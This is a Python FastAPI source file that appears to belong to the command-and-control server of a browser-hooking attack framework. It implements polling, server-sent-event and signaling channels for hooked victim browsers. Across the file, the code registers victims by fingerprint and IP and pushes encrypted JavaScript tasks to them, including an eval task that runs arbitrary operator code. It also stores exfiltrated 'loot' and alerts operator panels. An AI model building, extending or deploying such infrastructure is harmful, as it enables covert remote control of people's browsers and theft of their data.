"""
Alt-comms HTTP endpoints for hooks that cannot use WebSocket.

Supports three transport modes:
  - XHR long-polling: POST /api/hook/msg + GET /api/hook/poll/{sid}
  - SSE:              POST /api/hook/msg + GET /sse/{sid}
  - WebRTC signaling: POST /api/hook/signal (session bootstrap only)

All modes share the same session/task/loot infrastructure as the WS handler.
"""

from __future__ import annotations

import asyncio
import base64
import json
import logging
from pathlib import Path

from fastapi import APIRouter, Request, HTTPException
from fastapi.responses import StreamingResponse

from server.core.crypto import encrypt, decrypt, verify_resume_token, compute_resume_token
from server.core.session_manager import SessionManager
from server.core.task_queue import TaskQueue
from server.core.ws_handler import ws_handler
from server.models import AsyncSessionLocal
from server.models.loot import Loot

MODULES_DIR = Path(__file__).resolve().parent.parent.parent / "modules"

router = APIRouter(tags=["hook-comms"])
logger = logging.getLogger(__name__)

_sm = SessionManager()
_tq = TaskQueue()

# session_id -> AES-256 key (raw bytes) for HTTP-based sessions
_http_keys: dict[str, bytes] = {}

# session_id -> outbound/inbound sequence counters for HTTP-based sessions
_http_seq_out: dict[str, int] = {}
_http_seq_in: dict[str, int] = {}

# session_id -> list[asyncio.Queue] for SSE push
_sse_queues: dict[str, list[asyncio.Queue]] = {}

_MAX_SSE_PER_SESSION = 3
_MAX_SSE_GLOBAL = 500


# ------------------------------------------------------------------
# Helpers
# ------------------------------------------------------------------

def _load_module_code(module_name: str) -> str | None:
    js_path = MODULES_DIR / f"{module_name}.js"
    if not js_path.resolve().is_relative_to(MODULES_DIR.resolve()):
        logger.warning("Path traversal attempt blocked in module load: %s", module_name)
        return None
    if js_path.exists():
        return js_path.read_text(encoding="utf-8")
    for p in MODULES_DIR.rglob(f"{module_name}.js"):
        return p.read_text(encoding="utf-8")
    return None


def _build_task_payload(task: dict) -> dict:
    module_name = task.get("module_name", "")
    module_code = _load_module_code(module_name)

    if module_name == "eval":
        raw_code = task.get("args", {}).get("code", "")
        module_code = f"async function(args, api) {{ return eval({json.dumps(raw_code)}); }}"

    return {
        "type": "task",
        "tid": task.get("id", ""),
        "module": {
            "id": module_name,
            "tid": task.get("id", ""),
            "code": module_code or "",
            "args": task.get("args", {}),
        },
    }


async def _push_sse(session_id: str, data: str) -> None:
    for q in _sse_queues.get(session_id, []):
        try:
            q.put_nowait(data)
        except asyncio.QueueFull:
            pass


async def _handle_result(session_id: str, data: dict) -> None:
    task_id = data.get("tid", data.get("task_id", ""))
    result = data.get("result", {})
    success = data.get("success", True)

    async with AsyncSessionLocal() as db:
        if success:
            await _tq.complete(db, task_id, result)
        else:
            error = data.get("error", str(result))
            await _tq.fail(db, task_id, error)

    await ws_handler._notify_panels({
        "type": "task_complete",
        "task_id": task_id,
        "session_id": session_id,
        "success": success,
    })


async def _handle_loot(session_id: str, data: dict) -> None:
    category = data.get("category", "uncategorized")
    loot_data = data.get("data", {})
    source = data.get("source", "unknown")

    async with AsyncSessionLocal() as db:
        loot = Loot(
            session_id=session_id,
            category=category,
            data=loot_data,
            source=source,
        )
        db.add(loot)
        await db.commit()

    await ws_handler._notify_panels({
        "type": "loot_new",
        "session_id": session_id,
        "category": category,
    })


async def _handle_heartbeat(session_id: str) -> None:
    async with AsyncSessionLocal() as db:
        await _sm.heartbeat(db, session_id)


async def _do_checkin(request: Request, data: dict) -> dict:
    inner = data.get("data", {})
    fingerprint = inner.get("fingerprint", data.get("fingerprint", {}))
    ip = request.client.host if request.client else "unknown"
    user_agent = request.headers.get("user-agent", "unknown")
    vector = data.get("vector", "http")

    resume_sid = data.get("session_id")
    resume_token = data.get("resume_token")
    if resume_sid:
        if not resume_token:
            raise HTTPException(status_code=403, detail="Resume token required")
        async with AsyncSessionLocal() as db:
            existing = await _sm.get_session(db, resume_sid)
        if existing and existing.get("metadata_", {}).get("session_key"):
            key_b64 = existing["metadata_"]["session_key"]
            session_key = base64.b64decode(key_b64)
            if not verify_resume_token(resume_sid, session_key, resume_token):
                raise HTTPException(status_code=403, detail="Invalid resume token")
            _http_keys[resume_sid] = session_key
            _http_seq_out[resume_sid] = 0
            _http_seq_in[resume_sid] = 0
            async with AsyncSessionLocal() as db:
                await _sm.heartbeat(db, resume_sid)
            new_resume_token = compute_resume_token(resume_sid, session_key)
            await ws_handler._notify_panels({"type": "session_update", "session_id": resume_sid})
            return {
                "type": "config",
                "sid": resume_sid,
                "key": key_b64,
                "resume_token": new_resume_token,
                "status": "resumed",
            }

    async with AsyncSessionLocal() as db:
        reg = await _sm.register(
            db,
            fingerprint=fingerprint,
            ip=ip,
            user_agent=user_agent,
            vector=vector,
        )

    sid = reg["session_id"]
    key_b64 = reg["session_key"]
    _http_keys[sid] = base64.b64decode(key_b64)
    _http_seq_out[sid] = 0
    _http_seq_in[sid] = 0

    await ws_handler._notify_panels({"type": "session_new", "session_id": sid})

    return {
        "type": "config",
        "sid": sid,
        "key": key_b64,
        "resume_token": reg.get("resume_token", ""),
        "status": "registered",
    }


# ------------------------------------------------------------------
# POST /api/hook/msg — receive messages from hooks (checkin + encrypted)
# ------------------------------------------------------------------

@router.post("/api/hook/msg")
async def hook_msg(request: Request):
    body = await request.json()
    msg_type = body.get("type")

    if msg_type == "checkin":
        return await _do_checkin(request, body)

    sid = body.get("sid")
    if not sid:
        raise HTTPException(status_code=400, detail="missing sid")

    key = _http_keys.get(sid)
    if not key:
        raise HTTPException(status_code=401, detail="unknown session")

    payload_raw = body.get("payload", "")
    is_enc = body.get("enc", False)

    if is_enc and payload_raw:
        try:
            expected_seq = _http_seq_in.get(sid, 0)
            plaintext = decrypt(payload_raw, key, expected_seq=expected_seq)
            raw_bytes = base64.b64decode(payload_raw)
            actual_seq = int.from_bytes(raw_bytes[:4], "big")
            _http_seq_in[sid] = actual_seq + 1
            data = json.loads(plaintext)
        except Exception:
            raise HTTPException(status_code=400, detail="decryption failed")
    else:
        data = body

    inner_type = data.get("type")
    try:
        if inner_type == "result":
            await _handle_result(sid, data)
        elif inner_type == "loot":
            await _handle_loot(sid, data)
        elif inner_type == "heartbeat":
            await _handle_heartbeat(sid)
    except Exception:
        logger.exception("Error handling alt-comms '%s' from %s", inner_type, sid)

    return {"status": "ok"}


# ------------------------------------------------------------------
# GET /api/hook/poll/{sid} — return pending tasks (encrypted)
# ------------------------------------------------------------------

@router.get("/api/hook/poll/{sid}")
async def hook_poll(sid: str):
    key = _http_keys.get(sid)
    if not key:
        raise HTTPException(status_code=401, detail="unknown session")

    await _handle_heartbeat(sid)

    async with AsyncSessionLocal() as db:
        pending = await _tq.get_pending(db, sid)

    if not pending:
        return {"messages": []}

    messages = []
    async with AsyncSessionLocal() as db:
        for task in pending:
            payload = _build_task_payload(task)
            seq = _http_seq_out.get(sid, 0)
            _http_seq_out[sid] = seq + 1
            enc_payload = encrypt(json.dumps(payload), key, seq=seq)
            messages.append({"enc": True, "payload": enc_payload, "type": "task"})
            await _tq.mark_sent(db, task["id"])

    return {"messages": messages}


# ------------------------------------------------------------------
# GET /sse/{sid} — SSE stream pushing tasks/events to hooks
# ------------------------------------------------------------------

@router.get("/sse/{sid}")
async def hook_sse(sid: str):
    key = _http_keys.get(sid)
    if not key:
        raise HTTPException(status_code=401, detail="unknown session")

    total_sse = sum(len(qs) for qs in _sse_queues.values())
    if total_sse >= _MAX_SSE_GLOBAL:
        raise HTTPException(status_code=503, detail="SSE connection limit reached")
    if len(_sse_queues.get(sid, [])) >= _MAX_SSE_PER_SESSION:
        raise HTTPException(status_code=429, detail="Too many SSE connections for this session")

    q: asyncio.Queue = asyncio.Queue(maxsize=256)
    _sse_queues.setdefault(sid, []).append(q)

    async def event_stream():
        try:
            while True:
                # Check for pending tasks periodically
                async with AsyncSessionLocal() as db:
                    pending = await _tq.get_pending(db, sid)

                for task in pending:
                    payload = _build_task_payload(task)
                    seq = _http_seq_out.get(sid, 0)
                    _http_seq_out[sid] = seq + 1
                    enc_payload = encrypt(json.dumps(payload), key, seq=seq)
                    yield f"event: enc\ndata: {enc_payload}\n\n"
                    async with AsyncSessionLocal() as db:
                        await _tq.mark_sent(db, task["id"])

                # Also drain any push-queued events
                while not q.empty():
                    try:
                        data = q.get_nowait()
                        yield f"data: {data}\n\n"
                    except asyncio.QueueFull:
                        break

                # Heartbeat to keep connection alive + update last_seen
                await _handle_heartbeat(sid)
                yield ": heartbeat\n\n"

                await asyncio.sleep(5)
        except asyncio.CancelledError:
            pass
        finally:
            queues = _sse_queues.get(sid, [])
            if q in queues:
                queues.remove(q)
            if not queues:
                _sse_queues.pop(sid, None)

    return StreamingResponse(
        event_stream(),
        media_type="text/event-stream",
        headers={
            "Cache-Control": "no-cache",
            "Connection": "keep-alive",
            "X-Accel-Buffering": "no",
        },
    )


# ------------------------------------------------------------------
# POST /api/hook/signal — WebRTC signaling (session bootstrap)
# ------------------------------------------------------------------

@router.post("/api/hook/signal")
async def hook_signal(request: Request):
    body = await request.json()
    signal_type = body.get("type")

    if signal_type == "offer":
        reg = await _do_checkin(request, body)

        return {
            "type": "answer",
            "sid": reg["sid"],
            "key": reg["key"],
            "status": reg["status"],
            "sdp": None,
            "candidates": [],
            "fallback": "xhr_poll",
            "fallback_reason": "Server-side WebRTC peer requires aiortc — use XHR poll or SSE as primary channel",
        }

    raise HTTPException(status_code=400, detail="unsupported signal type")
